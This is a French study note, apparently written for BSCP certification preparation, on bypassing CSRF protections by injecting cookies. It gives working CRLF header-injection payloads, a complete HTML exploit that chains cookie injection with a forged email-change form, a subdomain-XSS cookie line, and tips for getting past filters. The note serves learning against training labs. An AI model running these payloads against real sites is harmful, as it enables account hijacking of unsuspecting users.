---
tags: [bscp, client-side, csrf, cookie]
niveau: practitioner
statut: en cours
---
# CSRF - Injection de cookie pour bypass

## En bref
- Plusieurs bypass CSRF reposent sur la capacité à poser un cookie dans le navigateur de la victime avant l'envoi du formulaire.
- Les deux cibles principales : poser un cookie `csrfKey` pour aligner le jeton attaquant à la session victime (JETON-4), ou poser un cookie `csrf` pour faire tomber un double-submit (JETON-5).
- La portée du cookie compte autant que sa valeur : il doit être renvoyé au moment du submit sur le bon Path et le bon Domain.

## Primitives d'injection
| Primitive | Pré-requis | Portée du cookie posé | Fiabilité |
| --- | --- | --- | --- |
| CRLF dans une valeur reflétée dans un header | paramètre reflété dans `Set-Cookie`, `Location` ou autre header | selon la cible et le Path du `Set-Cookie` | bonne, filtres CR/LF récents à vérifier |
| XSS sur un sous-domaine | XSS exploitable sur un sous-domaine | cookie posé par `document.cookie`, portée contrôlée via `Domain=.parent.com` | très bonne si la XSS est fiable |
| XSS sur l'application cible elle-même | XSS directe sur la cible | n'importe quel cookie | triviale, mais souvent la faille est déjà plus grave qu'un CSRF |
| Application sœur qui pose un cookie partagé | fonctionnalité légitime sur un sibling (préférences, login) | cookie avec `Domain=.parent.com` | selon le design |
| Response splitting via header reflété | reflet non filtré dans `Location` ou `Set-Cookie` | n'importe quel cookie | efficace mais rare |

## CRLF dans un header

### INJCOOKIE-1 - Détection
Repérer un paramètre reflété dans un header de réponse. Classique sur un paramètre `search` reflété dans `Set-Cookie` d'un cookie de dernière recherche, ou un paramètre de langue reflété dans `Location`.

Test de détection :
```http
GET /?search=foo%0d%0aSet-Cookie:%20canary=injected HTTP/1.1
Host: <lab-id>.web-security-academy.net
```
Observer la réponse brute dans Burp. Attendu :
```
HTTP/1.1 200 OK
...
Set-Cookie: LastSearchTerm=foo
Set-Cookie: canary=injected
...
```
Si le `Set-Cookie: canary=injected` apparaît sur une ligne propre, l'injection marche. Si la valeur reflétée contient `foo\r\nSet-Cookie:...` sur une seule ligne, le serveur filtre CR/LF et il faut une autre primitive.

### INJCOOKIE-2 - Pose d'un csrfKey
```http
GET /?search=foo%0d%0aSet-Cookie:%20csrfKey=INJECTED%3b%20SameSite=None HTTP/1.1
```
- `%0d%0a` = CRLF.
- `%3b` = `;` qui sépare les attributs du cookie.
- `SameSite=None` : garantit que le cookie est renvoyé sur les requêtes cross-site qui suivent.
- `Secure` est ajouté implicitement par le serveur quand la réponse est en HTTPS.

Exploit complet enchaînant pose + submit :
```html
<!-- INJCOOKIE-2 pose csrfKey + submit -->
<html><body>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="<JETON_LIE_A_K>">
  </form>
  <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrfKey=<K>%3b%20SameSite=None" onerror="document.forms[0].submit()">
</body></html>
```
L'`<img>` échoue à charger (la ressource n'est pas une image), `onerror` se déclenche après traitement des `Set-Cookie`, le `submit()` part avec le nouveau `csrfKey`.

### INJCOOKIE-3 - Pose d'un cookie pour double-submit
Mêmes mécanique, autre nom de cookie. L'attaquant choisit une valeur arbitraire identique des deux côtés.

```html
<!-- INJCOOKIE-3 pose csrf double-submit -->
<img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit()">
```
Côté formulaire, `<input name="csrf" value="fake">`.

## XSS sur un sous-domaine
Une XSS sur `cms.example.com` peut poser un cookie avec `Domain=.example.com`, qui sera renvoyé sur `app.example.com`.

```js
// INJCOOKIE-4 pose cookie via XSS sous-domaine
document.cookie = "csrfKey=<K>; Domain=.example.com; Path=/; SameSite=None; Secure";
```
À déclencher via la payload XSS reflétée sur le sibling (voir [[XSS]]). Le cookie ainsi posé aura une portée large ; il peut écraser un cookie existant du même nom sur la cible.

## Pièges
- Les navigateurs récents refusent `Set-Cookie` avec `SameSite=None` sans `Secure`. En HTTPS, le flag est implicite sur beaucoup de serveurs, mais pas tous. Si le cookie posé ne revient pas, ajouter explicitement `%3b%20Secure` à la payload.
- Un `Set-Cookie` sans `Path=` prend le Path courant du document comme Path cookie. Si l'injection se fait sur `/search`, le cookie aura `Path=/search` et ne sera pas renvoyé sur `/my-account/change-email`. Forcer `%3b%20Path=/` dans la payload.
- Un cookie du même nom déjà présent dans le navigateur de la victime peut masquer celui qu'on pose. Le navigateur choisit selon spécificité (Path plus long gagne) et ordre, pas selon date. Essayer d'écraser en posant avec le même Path et Domain.
- `document.cookie = ...` depuis un sous-domaine ne peut pas poser un cookie `HttpOnly`. Ce n'est pas bloquant : un `csrfKey` posé en non-HttpOnly fonctionne pour le bypass CSRF, le serveur le lit pareil.
- Filtres CR/LF : beaucoup de frameworks modernes refusent les caractères `\r` et `\n` dans les valeurs reflétées. Tester aussi `%0a` seul (LF) et des doubles encodages (`%250d%250a`) selon la chaîne de traitement.

## Labs liés
- *CSRF where token is tied to non-session cookie* (voir [[CSRF]], Lab 5) : exemple canonique de CRLF + csrfKey.
- *CSRF where token is duplicated in cookie* (Lab 6) : CRLF + double-submit.

## Liens
- [[CSRF]] : note principale.
- [[CSRF-bypass-jeton]] : où ces primitives sont consommées (JETON-4 et JETON-5).
- [[XSS]] : pour la variante par sous-domaine.
- [[Payloads-cheatsheet]] : références `CSRF-C*`.
